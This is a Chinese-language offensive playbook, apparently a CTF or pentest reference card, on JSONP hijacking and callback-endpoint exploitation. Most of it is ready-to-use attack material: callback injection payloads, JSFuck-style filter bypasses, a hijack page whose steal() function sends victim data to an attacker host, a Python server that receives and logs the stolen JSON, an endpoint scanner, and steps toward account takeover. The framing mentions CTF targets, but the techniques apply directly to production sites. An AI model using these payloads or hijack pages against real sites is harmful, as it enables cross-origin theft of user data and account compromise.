---
title: JSONP 劫持与回调端点利用
categories: ["web"]
topics: ["JSONP 劫持", "callback 参数注入", "跨域数据读取", "原型污染组合", "CORS 与 JSONP 共存"]
signals: ["jsonp", "callback", "jsoncallback", "crossDomain", "XSSI"]
load_when: 目标返回 JSONP 包装（callback(...)）或存在 cb/jsonp 类参数，需要跨域读取敏感数据或把回显升级为脚本执行时
---

# JSONP 劫持与回调端点利用

> **适用版本**：浏览器全版本（JSONP 为协议级行为，不随浏览器版本变化）；Spring MVC 4.x–5.3、Express 4.x、jQuery 1.x–3.x、各类国产 CMS 的 JSONP 封装
> **最后更新**：2026-12-06
> **覆盖**：callback 参数注入、字符集过滤绕过、跨域读取敏感数据、与原型污染的组合利用、CORS/JSONP 共存时的取数路径、CTF 场景下的回调端点挖掘
> **参考**：WHATWG Fetch 规范、CORS 规范（W3C）、jQuery ajax 文档、PortSwigger Web Security Academy

**目录**
- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

**第一信号**：任意接口在 URL 里带 `callback=`、`cb=`、`jsonp=`、`jsoncallback=`、`_callback=`、`jQuery123456_=`（jQuery 自动生成）之一，且响应体形如 `cbname({"a":1})` 或 `/**/cbname&&cbname(...)`。响应头通常是 `Content-Type: application/javascript` 且**没有** `X-Content-Type-Options: nosniff`。

第二个信号：`Content-Type: text/html` 但内容是 JSON——旧版浏览器/某些代理会把它当 HTML 解析，此时 `<script>` 标签引入即可执行，属于"JSONP 化的 XSSI"。

**5 分钟命令清单（bash）**

```bash
# 1. 基础探测：回调是否被原样回显
curl -s 'https://target/api/user?callback=AAAA' | head -c 200

# 2. 是否允许任意名字（非法标识符也能回显 → 可直接注入）
for p in 'a-b' 'a.b' 'alert(1)' 'a/*x*/b' '[]' '(function(){})()' ; do
  printf '=== %s\n' "$p"
  curl -s -G --data-urlencode "callback=$p" 'https://target/api/user' | head -c 160; echo
done

# 3. 检查响应头三件套
curl -sI 'https://target/api/user?callback=x' | grep -Ei 'content-type|x-content-type|access-control'

# 4. 是否存在 CORS 通配（决定是否能绕过 JSONP 直接 fetch）
curl -s -H 'Origin: https://evil.tld' -I 'https://target/api/user' | grep -i access-control

# 5. 目录级回调端点扫描（见工具模板）
```

**端点挖掘思路**：JSONP 端点往往不是主业务接口，而是历史遗留的"跨域数据接口"——SEO 计数、天气/汇率小部件、单点登录的 `checkLogin`、评论数、点赞数、分享计数。优先在 `/api/`、`/widget/`、`/js/`、`/service/`、`/jsonp/` 下找带 `callback` 的脚本引用，从前端 JS 里正则 `callback=|cb=|jsonp=` 反向收集。

| 现象 | 推断 |
|---|---|
| 响应 `cb({"k":"v"})`，`Content-Type: application/javascript` | 标准 JSONP，可直接跨域取数（**已验证**） |
| 响应 `cb({"k":"v"})`，`Content-Type: application/json` | 现代浏览器拒绝作为脚本执行，需 `nosniff` 缺失 + 旧浏览器或 mime 混淆 |
| 响应 `cb({"k":"v"})`，无 `nosniff`，`text/html` | 可当 HTML 解析，存在 XSSI 附加面（**需实测**） |
| `callback` 传入 `alert(1)` 原样回显 | 直接反射型 XSS，无需 JSONP 劫持（**已验证**） |
| `callback` 传入 `a.b` 回显为 `a.b(...)` | 可用 `window.a={b:fn}` 形式劫持，兼容点号过滤 |
| 回调被过滤成 `callback` 或抛 400 | 有白名单/字符集校验，走[常见变体与绕过](#常见变体与绕过) |

## 核心知识点

### JSONP 的本质：把数据文件当脚本执行

`<script src>` 不受同源策略约束（这是 script 标签的历史豁免）。JSONP 服务端把 JSON 包一层函数调用返回，于是浏览器加载后就地执行 `cb({...})`。攻击者若能控制 `cb` 这个名字，就等于控制了"数据被交给谁"——把 `cb` 换成自己页面上定义的函数，敏感数据就成为自己函数的入参。**这不需要任何 CORS 头，也不需要受害者点击以外的任何交互**。

关键前提只有三条：① 响应被当作脚本执行（`application/javascript` 或 `nosniff` 缺失）；② 回调名可控或可预测；③ 数据接口带 `Cookie` 鉴权（`SameSite` 为 `None` 或 `Lax` 下顶层导航/子资源加载仍会带 cookie；`Strict` 则会阻断，这是 2020 年后重要的失效条件）。

### callback 参数注入的四种落点

1. **函数名注入**：`callback=alert(1)//` → 响应 `alert(1)//({...})`，脚本执行。
2. **表达式注入**：`callback=(function(){/*` 配 `*/})()` 之类的注释包裹，绕过简单正则。
3. **属性链注入**：`callback=window.location=...`，用于把响应改成跳转。
4. **点号/括号链**：`callback=a.b.c` 在目标页面已定义 `a.b.c` 时可静默取数，不触发任何可见行为。

**已验证**的经典 payload 集（按过滤强度递增）：

```text
callback=alert(1)              # 无过滤
callback=alert(document.domain)//
callback=alert(1);//
callback=(alert)(1)
callback=alert`1`              # 反引号调用，绕过括号黑名单
callback=a=>alert(1)           # 箭头函数
callback=[]().constructor      # 字符集受限时构造
callback=top.location='//evil.tld'
```

### 字符集过滤绕过：`[]()._` 世界

当服务端正则只允许 `[a-zA-Z0-9_.\[\]()]`（这是很多"安全修复"的实际形态），没有引号、没有关键字。此时用 JSFuck 式的构造：

```js
// 目标：执行 alert(1)，只用 []()._ 与数字
// 关键构件
[]+[]            // ""
[]+{}            // "[object Object]"
(![]+[])[+[]]    // "f"  (false 的第 0 位)
[]["filter"]     // 拿到 Function 构造器的路径之一
[]["filter"]["constructor"]("alert(1)")()
```

完整可用的最短链（**已验证**于 Chrome/Firefox 当前版本）：

```js
[].filter.constructor("alert(1)")()
```

因为 `[].filter` 是函数实例，`constructor` 即 `Function`，可以字符串构造任意代码。这个链只用 `[]`、`.`、`(`、`)`、`"`——若引号也被禁，则改走：

```js
[]["filter"]["constructor"]("return 1")()
```

若连字符串字面量都不能出现，从 `[]+[]` 拼字符（JSFuck 完整版需要约 2000 字符，通常用工具生成，见 [jsfuck.com](https://jsfuck.com/)）。

### 跨域读取敏感数据：从"能执行"到"能带走"

执行只是手段，**取数**才是目的。三种外带路径：

1. **同步外带**：`callback=location='//attacker/?d='` 不可行（数据在参数里），改用 `callback=eval` 配合 `window.name`——但更简单的是自定义函数：
   ```js
   // attacker 页
   function steal(d){ new Image().src='//attacker/log?d='+encodeURIComponent(JSON.stringify(d)); }
   ```
   然后 `<script src="https://target/api/me?callback=steal">`。**这是最可靠的路径**（已验证）。
2. **`__proto__` 污染外带**：若 `callback` 允许点号，用 `callback=a.b` 把数据挂到全局对象，再由攻击页轮询读取（受同源限制，仅当攻击页与目标同源时不成立，故一般不用）。
3. **CORS 替代**：若 `Access-Control-Allow-Origin: *` 且接口不带凭据即可读，直接 `fetch`，无需 JSONP；若 `ACAO` 反射 `Origin` 且 `Allow-Credentials: true`，则完整跨域带凭据读取（见下节）。

### JSONP 与原型污染的组合：`callback=__proto__`

JSONP 响应是 `cb({...})` 形式，浏览器执行时会把对象字面量传给 `cb`。若服务端**不校验回调名**且该名字可解析为属性路径，把 `callback` 设为 `__proto__` 时某些实现生成 `__proto__({...})`——这会抛错，不产生污染。真正有杀伤力的组合是另外两条：

- **客户端合并**：攻击页用同源 `iframe`/`postMessage` 通道把污染数据推给目标页，再借 JSONP 端点回显（少见，CTF 中有）。
- **服务端污染**：JSONP 端点同时接受 `?__proto__[polluted]=1` 这类 query 解析（qs/`URLSearchParams` 宽松解析器），先污染 `Object.prototype`，再触发 `cb` 内的深合并导致 RCE/绕过。这条**需实测**，取决于后端 query parser（Express 4.x 的 `qs` 默认可解析 `a[b]=c` 且 `allowPrototypes` 为 false，故现代 Express 默认不可利用）。

CTF 中更常见的写法：`?callback=x&__proto__=1` 交给 lodash `_.merge` 后导致 `isAdmin` 污染，再用 JSONP 回显验证是否污染成功。

### CORS 与 JSONP 共存时的取数路径选择

| 目标配置 | 首选路径 | 原因 |
|---|---|---|
| 仅 JSONP，无 CORS 头 | `<script src>` 劫持 | 唯一可行 |
| JSONP + `ACAO: *`（无凭据） | `fetch` | 更干净，可读 body |
| JSONP + `ACAO: <反射 Origin>` + `Allow-Credentials: true` | `fetch(..., {credentials:'include'})` | 可读任意字段，不受回调名限制 |
| JSONP + `ACAO: *` + `Allow-Credentials: true` | 浏览器拒绝，退回 `<script src>` | 规范禁止通配+凭据 |
| 无 JSONP，`ACAO` 反射但 `Origin` 校验前缀/后缀 | 注册 `target.com.evil.tld` 或 `evil-target.com` 域名 | 后缀匹配缺陷 |
| `ACAO` 反射 + `null` Origin 可接受 | `<iframe sandbox>` 或 `data:` URL 发起请求 | 沙箱 iframe 的 Origin 为 `null` |

**注意**：`SameSite=Strict` 的 Cookie 在跨站 `<script src>` 请求中不会被发送，JSONP 劫持直接失效——这是实战中最常见的"打不通"原因，**务必先确认 Cookie 属性**（`curl -i` 看 `Set-Cookie`）。

### CTF 中的回调端点挖掘

固定套路清单（按命中率排序，均为实战/题解中出现过的形态）：

```text
/api/user/info?callback=
/api/v1/me?cb=
/sso/checkLogin?jsoncallback=
/widget/count?callback=
/service/weather?callback=
/api/comment/count?callback=
/login/status?callback=
/search/suggest?callback=
/getData?callback=          # 万能名
/json/xxx.json?callback=    # 静态 JSON 也能被包装
```

挖掘脚本思路：对目标站点所有 JS 文件 grep `callback=`，抽出路径后拼接 `?callback=test123`，用 `-H 'Cookie: ...'` 带受害者凭据请求，判断回显是否被包裹。若返回 `test123({...})` 且含 `username`/`email`/`phone`/`token`，即可写利用页。

## 攻击链与解题流程

### Step 1 确认回调可控性

**目的**：区分"固定回调名"与"任意回调名"，后者才是劫持入口。
**命令**：
```bash
for n in AAAA test123 a-b 'a.b' 'alert(1)' '[]'; do
  enc=$(python3 -c "import urllib.parse,sys;print(urllib.parse.quote(sys.argv[1]))" "$n")
  printf '%-12s -> ' "$n"
  curl -s "https://target/api/me?callback=$enc" | head -c 80; echo
done
```
**前提**：接口存在且带受害者 Cookie 时返回敏感字段。
**失败分支**：全部回显 `callback(...)` 固定名 → 放弃 JSONP 面，转 CORS 或 XSSI；回显 400 → 有白名单，收集合法值（常见 `callback`、`cb`、`jsonp`、`jQuery_xxx`）后尝试 `\u0063allback` 或大小写变体。

### Step 2 判定响应能否作为脚本执行

**目的**：排除 `nosniff` + `application/json` 的死路。
**命令**：
```bash
curl -sI 'https://target/api/me?callback=x' | grep -Ei 'content-type|x-content-type|content-disposition'
```
**前提**：无。
**失败分支**：`Content-Type: application/json` 且带 `X-Content-Type-Options: nosniff` → 现代浏览器不会执行，但 **CTF 靶机常用旧版浏览器/无头 Chrome 关闭 nosniff 检查**，仍需尝试；若确认不可执行，改找 `text/html` 或 `text/javascript` 的同类端点。

### Step 3 确认凭据随请求发送

**目的**：Cookie 的 `SameSite`/`Secure`/`HttpOnly` 决定劫持是否成立（`HttpOnly` 不影响 JSONP，因为不读 `document.cookie`）。
**命令**：
```bash
curl -s -i -H 'Cookie: SESSIONID=test' 'https://target/api/me?callback=x' | grep -Ei 'set-cookie'
```
或用浏览器 DevTools → Application → Cookies 看 `SameSite` 列。
**前提**：需要一次合法登录拿到 Cookie。
**失败分支**：`SameSite=Strict` → JSONP 失效，改走"同站 XSS + 相对路径请求"或寻找 `SameSite=None` 的接口；会话绑 IP/UA → 攻击页需同出口，放弃。

### Step 4 构造劫持页面并外带

**目的**：把跨域数据落到攻击者服务器。
**命令**（保存为 `evil.html`，用 `python3 -m http.server 8000` 托管）：
```html
<!doctype html><meta charset="utf-8">
<script>
function steal(d){
  new Image().src = 'http://127.0.0.1:8000/log?d=' + encodeURIComponent(JSON.stringify(d));
}
</script>
<script src="https://target/api/me?callback=steal"></script>
<script src="https://target/api/order/list?callback=steal"></script>
```
**前提**：Step 1–3 全部通过。
**失败分支**：`steal` 未定义导致 `ReferenceError`（脚本顺序问题，函数必须在前）；数据太大触发 URL 长度限制 → 改 `fetch('http://attacker/log',{method:'POST',body:...})`（此处为攻击者域，不受限）。

### Step 5 升级：从取数到账号接管

**目的**：把泄露的 `token`/`csrf`/`email` 变成实际控制权。
**命令**：拿到 `csrf_token` 后，用受害者浏览器上下文发起改密/绑邮请求（需配合 CSRF 或 XSS）。
**前提**：泄露字段中含可复用的凭据或可绕过二次验证的信息。
**失败分支**：只泄露非敏感字段（昵称、头像）→ 结论降级为"信息泄露"，在 CTF 中通常仍需提交 flag 位置，检查是否在其他端点。

## 常见变体与绕过

**1. 白名单回调名 + 点号链**
允许 `^[a-zA-Z0-9_.]+$` 时，`callback=a.b` 生成 `a.b({...})`。若页面已存在 `a.b`，数据静默流入；若不存在则报错。绕过：先确认全局作用域有哪些可写对象（`window.name`、`window.parent`），或用 `callback=location` 之类把对象当函数调用（多半失败）。

**2. Unicode 转义绕过关键字过滤**
`callback=\u0061lert(1)` 在 JS 里等价于 `alert(1)`，但多数正则不匹配 `\u`。同理 `\x61lert`。**已验证**在只做字符串 `alert` 黑名单的实现上有效。

**3. 注释包裹**
`callback=/**/alert(1)/**/` 或 `callback=alert(1)//`，用于破坏 `cb(` 拼接后的语法但仍可执行。

**4. `callback` 数组参数（PHP/Express 参数污染）**
`?callback[]=steal` 或 `?callback=steal&callback=alert(1)`，后端取第一个/最后一个不一致时产生绕过。PHP 的 `$_GET['callback']` 遇数组会返回 `Array` 导致 500，可作探测信号。

**5. MIME 混淆**
`?callback=x&_=1.json` 让反代按 `.json` 后缀设置 `Content-Type: application/json`，但 `nosniff` 缺失时老浏览器仍执行。CTF 中常配合 `X-Content-Type-Options` 被反代剥离的场景。

**6. JSONP + `document.domain` 放宽**
若目标页执行 `document.domain = 'target.com'`，则 `a.target.com` 与 `target.com` 同源，可从子域页面直接读主域 JSONP 结果（无需外带）。适用于有多子域的靶场。

**7. 回调名长度限制绕过**
部分实现截断到 64/128 字符。JSFuck payload 超长 → 用 `[].filter.constructor` 短链（约 30 字符）或把 payload 放 `location.hash` 由页面自身 `eval`（需 XSS 配合）。

**8. 双写/编码 `callback`**
`?call%62ack=steal`、`?Callback=steal`、`?CALLBACK=steal`——后端大小写不敏感而 WAF 规则敏感时绕过。

**9. 静态 JSON + JSONP 包装**
`/data.json?callback=steal` 若 CDN 支持动态包装（部分老版本 nginx-jsonp 模块），可把任意静态 JSON 变成可取数端点。

## 工具与脚本模板

### 依赖与版本

| 工具 | 版本 | 用途 | 备注 |
|---|---|---|---|
| curl | ≥7.68 | 手工探测、`--data-urlencode` | 必装 |
| python3 | ≥3.8 | 编码与批量脚本 | 必装 |
| ffuf | ≥1.5 | 回调端点 fuzz | 可选 |
| Burp Suite | ≥2023 | 手工改包、Repeater 对比 | 可选 |
| Chrome/Firefox | 最新 | 验证实际执行行为 | 必装（勿只信 curl） |
| jsfuck 编码器 | 在线/本地 | 生成字符集受限 payload | 可选 |

### 模板 1：批量 JSONP 端点探测（python3）

```python
#!/usr/bin/env python3
# jsonp_scan.py — 探测一批 URL 是否存在可控 JSONP 回调
import sys, re, json, urllib.parse, urllib.request

ENDPOINTS = [l.strip() for l in open(sys.argv[1]) if l.strip()]
COOKIE    = sys.argv[2] if len(sys.argv) > 2 else None
MARK      = "zzq123cb"

def fetch(url):
    req = urllib.request.Request(url, headers={"User-Agent": "Mozilla/5.0"})
    if COOKIE:
        req.add_header("Cookie", COOKIE)
    with urllib.request.urlopen(req, timeout=10) as r:
        return r.status, dict(r.headers), r.read(4096).decode("utf-8", "replace")

for ep in ENDPOINTS:
    sep = "&" if "?" in ep else "?"
    url = f"{ep}{sep}callback={MARK}"
    try:
        st, hd, body = fetch(url)
    except Exception as e:
        print(f"[ERR ] {ep}  {e}"); continue
    head = body[:200]
    wrapped = re.match(rf"^\s*(/\*\*/)?\s*{re.escape(MARK)}\s*\(", head)
    ct = hd.get("Content-Type", "")
    nosniff = hd.get("X-Content-Type-Options", "")
    print(f"[{st}] jsonp={bool(wrapped)!s:5} ct={ct:28} nosniff={nosniff or '-'}  {ep}")
    if wrapped:
        print("       head:", head.replace("\n", " ")[:140])
```

用法：`printf '%s\n' 'https://t/api/me' 'https://t/api/order' > eps.txt && python3 jsonp_scan.py eps.txt 'SESSION=xxx'`

### 模板 2：劫持页 + 日志接收器（单文件）

```python
#!/usr/bin/env python3
# jsonp_hijack.py — 起一个监听服务，托管劫持页并打印回带数据
# 用法：TARGET=https://target/api/me CALLBACK=steal python3 jsonp_hijack.py
import os, json, urllib.parse, http.server, socketserver

TARGET   = os.environ.get("TARGET", "https://target/api/me")
CALLBACK = os.environ.get("CALLBACK", "steal")
PAGE = f"""<!doctype html><html><body><h1>loading</h1>
<script>
function {CALLBACK}(d){{
  fetch('/log', {{method:'POST', body: JSON.stringify(d)}});
}}
</script>
<script src="{TARGET}{'&' if '?' in TARGET else '?'}callback={CALLBACK}"></script>
</body></html>""".encode()

class H(http.server.BaseHTTPRequestHandler):
    def do_GET(self):
        self.send_response(200); self.send_header("Content-Type","text/html")
        self.end_headers(); self.wfile.write(PAGE)
    def do_POST(self):
        n = int(self.headers.get("Content-Length", 0))
        print("[DATA]", self.rfile.read(n).decode("utf-8","replace"), flush=True)
        self.send_response(204); self.end_headers()

socketserver.TCPServer(("0.0.0.0", 8000), H).serve_forever()
```

## 易错点与验证

| 易错点 | 症状 | 验证方法 |
|---|---|---|
| 只测 curl 不做浏览器验证 | curl 返回 `steal({...})` 看着完美，浏览器里根本不执行 | 用 Chrome DevTools → Network 看该脚本的 `Type` 是否为 `script`，Console 是否有 `Refused to execute script ... MIME type` |
| 忽略 `SameSite=Strict` | 手工用 curl 带 Cookie 请求成功，浏览器跨站加载脚本时无 Cookie，返回 401 | 在攻击页 DevTools 看该请求的 Request Headers 是否有 `Cookie`；对比 `Set-Cookie` 里的 `SameSite=` |
| 用 `HttpOnly` 判定不可劫持 | 误判为"读不到 cookie 所以打不了" | JSONP 劫持读的是响应体而非 `document.cookie`，`HttpOnly` 完全不影响；只看 `SameSite` |
| 回调名含 `.` 就当成功 | 生成 `a.b({...})` 但页面无 `a.b`，抛 `TypeError: a is not defined` | Console 看报错；正确做法是让 `callback` 为**已定义的全局函数名** |
| 数据量大导致外带失败 | `new Image().src` 拼接超 2KB 被截断 | 改用 `fetch(...,{method:'POST',body})` 到攻击者域，或分片外带 |
| 忽略 CORS 优先级 | 明明有 `ACAO:*` 却硬写 JSONP，浪费构造 | 先 `curl -H 'Origin: https://evil.tld' -I`，有 CORS 就用 `fetch` |
| 在 HTTPS 攻击页请求 HTTP 端点 | 被混合内容策略静默阻止 | 确认协议一致；或把端点升级到 https |
| 靶场关闭了 `nosniff` 检查就以为通用 | 本地打通，实战全挂 | 明确标注结论适用范围：CTF 靶机 vs 生产浏览器 |
| 过滤正则只挡小写 | `?Callback=alert(1)` 绕过 | 逐个试大小写与 `%xx` 编码变体 |

## 进阶方向

- **XSSI（Cross-Site Script Inclusion）**：即使不是 JSONP，任何"把数据当脚本"的响应都危险——如带 `<script src="/api/config.js">` 的配置接口、`var user = {...}` 形式的 JS 变量声明。攻击者用 `Object.prototype` setter 拦截赋值即可跨域读值（`defineProperty` 陷阱技巧），无需回调名。**需实测**浏览器版本行为。
- **JSONP + Service Worker**：攻击者注册 SW 后可在同源下重放/读取后续 JSONP 响应，绕过一次性 token。
- **`Content-Security-Policy` 交互**：目标页若有 `script-src 'self'`，攻击页不受其约束（CSP 只作用于自身页面），但若目标把 JSONP 结果注入自身 DOM（`innerHTML` 执行内联脚本），则受 CSP 限制。
- **`callback` 与模板注入**：少数实现把回调名拼进模板引擎（如 Vue/Handlebars 服务端渲染），`{{7*7}}` 可探测 SSTI，与 JSONP 面交叉。
- **协议层对抗**：`Content-Type: application/json` + `nosniff` 是现代默认；寻找"反代剥离 nosniff"或"老版本中间件默认不加头"的资产，是实战中的主要差异点。

## 参考来源

1. WHATWG Fetch Standard — https://fetch.spec.whatwg.org/（访问于 2026-12-06）
2. Cross-Origin Resource Sharing (W3C) — https://www.w3.org/TR/cors/（访问于 2026-12-06）
3. PortSwigger: Cross-origin resource sharing (CORS) — https://portswigger.net/web-security/cors（访问于 2026-12-06）
4. OWASP WSTG: Testing Cross Origin Resource Sharing — https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/11-Client-side_Testing/11-Testing_Cross_Origin_Resource_Sharing（访问于 2026-12-06）
5. MDN: SameSite cookies — https://developer.mozilla.org/en-US/docs/Web/HTTP/Headers/Set-Cookie/SameSite（访问于 2026-12-06）
6. MDN: X-Content-Type-Options — https://developer.mozilla.org/en-US/docs/Web/HTTP/Headers/X-Content-Type-Options（访问于 2026-12-06）
7. JSONP - Wikipedia — https://en.wikipedia.org/wiki/JSONP（访问于 2026-12-06）
8. HackTricks: JSONP / CORS abuse — https://book.hacktricks.xyz/pentesting-web/cors-bypass（访问于 2026-12-06）
9. JSFuck 编码器 — https://jsfuck.com/（访问于 2026-12-06）
